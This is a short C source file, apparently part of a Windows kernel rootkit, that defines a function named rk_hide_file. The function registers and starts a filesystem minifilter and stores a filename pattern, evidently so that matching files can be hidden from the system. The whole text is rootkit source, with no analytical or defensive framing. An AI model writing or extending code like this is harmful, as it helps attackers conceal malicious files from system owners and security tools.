#include "../include/leviathan.h"
NTSTATUS rk_hide_file(const wchar_t*pt){NTSTATUS s=FltRegisterFilter(g_rk_filter.DriverObject,&rk_filter_registration,&g_rk_filter.Filter);if(!NT_SUCCESS(s))return s;s=FltStartFiltering(g_rk_filter.Filter);if(!NT_SUCCESS(s)){FltUnregisterFilter(g_rk_filter.Filter);return s;}RtlInitUnicodeString(&g_rk_filter.Pattern,pt);return STATUS_SUCCESS;}
